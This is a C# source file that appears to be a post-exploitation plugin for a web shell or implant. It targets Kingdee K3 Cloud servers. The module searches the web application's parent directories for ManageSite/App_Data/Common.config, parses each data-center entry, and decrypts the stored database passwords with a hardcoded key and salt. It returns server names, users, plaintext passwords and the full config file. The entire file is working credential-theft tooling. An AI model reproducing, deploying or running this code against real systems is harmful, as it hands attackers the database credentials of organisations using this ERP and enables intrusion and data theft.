using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class KingdeeModule
    {
        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "kingdee";
            o["typeName"] = "KingdeeModule";
            o["methods"] = new string[] { "info", "getdb", "run", "list" };
            o["description"] = "Read Kingdee K3 Cloud ManageSite/App_Data/Common.config and decrypt DB passwords";
            return o;
        }

        public object getdb(IDictionary<string, object> args) { return Execute(args); }
        public object run(IDictionary<string, object> args) { return Execute(args); }
        public object list(IDictionary<string, object> args) { return Execute(args); }

        private static readonly byte[] Salt = new byte[] { 170, 158, 19, 99, 114, 55, 67, 210, 14, 56, 18, 231, 8, 157, 121, 66 };

        private static string Decrypt(string b64)
        {
            Rfc2898DeriveBytes kdf = new Rfc2898DeriveBytes("kingdee@k3cloud", Salt);
            byte[] key = kdf.GetBytes(32);
            byte[] iv = kdf.GetBytes(16);
            RijndaelManaged aes = new RijndaelManaged();
            aes.Key = key;
            aes.IV = iv;
            aes.Mode = CipherMode.CBC;
            aes.Padding = PaddingMode.PKCS7;
            byte[] data = Convert.FromBase64String(b64);
            ICryptoTransform dec = aes.CreateDecryptor();
            byte[] plain = dec.TransformFinalBlock(data, 0, data.Length);
            return Encoding.UTF8.GetString(plain);
        }

        private static object Execute(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            List<string> candidates = new List<string>();
            StringBuilder output = new StringBuilder();
            try
            {
                string explicitPath = Util.StrArg(args, new string[] { "path", "config", "configPath", "file" }, "");
                if (explicitPath.Length > 0) candidates.Add(explicitPath);
                string baseDir = Util.StrArg(args, new string[] { "baseDir", "dir" }, "");
                if (baseDir.Length == 0) baseDir = AppDomain.CurrentDomain.BaseDirectory;
                AddRootCandidates(candidates, baseDir);
                try
                {
                    string appPath = HttpRuntime.AppDomainAppPath;
                    if (!string.IsNullOrEmpty(appPath)) AddRootCandidates(candidates, appPath);
                }
                catch (Exception) { }
                string found = null;
                for (int i = 0; i < candidates.Count; i++)
                {
                    try
                    {
                        if (File.Exists(candidates[i])) { found = Path.GetFullPath(candidates[i]); break; }
                    }
                    catch (Exception) { }
                }
                if (found == null)
                {
                    o["success"] = true;
                    o["module"] = "kingdee";
                    o["found"] = false;
                    o["searched"] = candidates.ToArray();
                    o["output"] = "Common.config not found";
                    o["datacenters"] = new List<object>();
                    return o;
                }
                string text = File.ReadAllText(found);
                output.AppendLine("------Path------");
                output.AppendLine(found);
                output.AppendLine("------Dbinfo------");
                List<object> centers = new List<object>();
                XmlDocument doc = new XmlDocument();
                doc.XmlResolver = null;
                doc.LoadXml(text);
                XmlNodeList nodes = doc.SelectNodes("//mcdc/managementCenter");
                if (nodes != null)
                {
                    for (int i = 0; i < nodes.Count; i++)
                    {
                        XmlNode n = nodes[i];
                        if (n.Attributes == null) continue;
                        Dictionary<string, object> c = new Dictionary<string, object>();
                        c["enabled"] = Attr(n, "Enabled");
                        c["dataCenterID"] = Attr(n, "DataCenterID");
                        c["dataCenterNumber"] = Attr(n, "DataCenterNumber");
                        c["dataCenterName"] = Attr(n, "DataCenterName");
                        c["databaseEntity"] = Attr(n, "DatabaseEntity");
                        c["databaseType"] = Attr(n, "DatabaseType");
                        c["createTime"] = Attr(n, "CreateTime");
                        c["dbServerInstance"] = Attr(n, "DbServerInstance");
                        c["dbUser"] = Attr(n, "DbUser");
                        string enc = Attr(n, "Encrypted");
                        string pwdRaw = Attr(n, "DbPassword");
                        string pwd = pwdRaw;
                        if (enc == "3")
                        {
                            try { pwd = Decrypt(pwdRaw); }
                            catch (Exception) { pwd = pwdRaw; }
                        }
                        c["dbPassword"] = pwd;
                        c["dbPasswordRaw"] = pwdRaw;
                        c["id"] = Attr(n, "Id");
                        c["encrypted"] = enc;
                        centers.Add(c);
                        output.AppendLine("Enabled: " + c["enabled"]);
                        output.AppendLine("DataCenterID: " + c["dataCenterID"]);
                        output.AppendLine("DataCenterNumber: " + c["dataCenterNumber"]);
                        output.AppendLine("DataCenterName: " + c["dataCenterName"]);
                        output.AppendLine("DatabaseEntity: " + c["databaseEntity"]);
                        output.AppendLine("DatabaseType: " + c["databaseType"]);
                        output.AppendLine("DbServerInstance: " + c["dbServerInstance"]);
                        output.AppendLine("DbUser: " + c["dbUser"]);
                        output.AppendLine("DbPassword: " + pwd);
                        output.AppendLine("Id: " + c["id"]);
                        output.AppendLine("Encrypted: " + enc);
                        output.AppendLine("");
                    }
                }
                output.AppendLine("------original------");
                output.AppendLine(text);
                o["success"] = true;
                o["module"] = "kingdee";
                o["found"] = true;
                o["path"] = found;
                o["datacenters"] = centers;
                o["output"] = output.ToString();
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("KINGDEE_ERROR", PostEx3Util.RootMessage(ex));
            }
        }

        private static string Attr(XmlNode n, string name)
        {
            XmlAttribute a = n.Attributes[name];
            return a == null ? "" : a.Value;
        }

        private static void AddRootCandidates(List<string> candidates, string root)
        {
            if (string.IsNullOrEmpty(root)) return;
            string cur = root.TrimEnd('\\', '/');
            for (int depth = 0; depth < 5 && cur.Length > 0; depth++)
            {
                string low = cur.ToLowerInvariant();
                int idx = low.IndexOf("website");
                if (idx >= 0)
                {
                    string prefix = cur.Substring(0, idx);
                    candidates.Add(prefix + "ManageSite\\App_Data\\Common.config");
                    candidates.Add(prefix + "ManageSite/App_Data/Common.config");
                }
                candidates.Add(cur + "\\ManageSite\\App_Data\\Common.config");
                candidates.Add(cur + "\\..\\ManageSite\\App_Data\\Common.config");
                try
                {
                    DirectoryInfo di = Directory.GetParent(cur);
                    if (di == null) break;
                    cur = di.FullName;
                }
                catch (Exception) { break; }
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("kingdee", new KingdeeModule());
        }
    }
}
